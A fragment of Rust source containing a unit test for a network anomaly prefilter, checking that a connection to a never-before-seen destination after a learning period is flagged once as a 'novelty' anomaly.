    fn novelty_flags_first_seen_destination_after_learning() {
        let mut pf = Prefilter::new(PrefilterConfig {
            learning_ns: Some(1_000),
            ..Default::default()
        });
        assert!(pf.push(connect(0, "10.0.0.1:443")).is_none());
        assert!(pf.push(connect(2_000, "10.0.0.1:443")).is_none());
        let c = pf.push(connect(3_000, "203.0.113.5:4444")).unwrap();
        assert_eq!(
            (c.decision, c.kind, c.rule.as_str()),
            (Decision::Ambiguous, Kind::Anomaly, "novelty")
        );
        assert!(pf.push(connect(4_000, "203.0.113.5:4444")).is_none());
    }
}
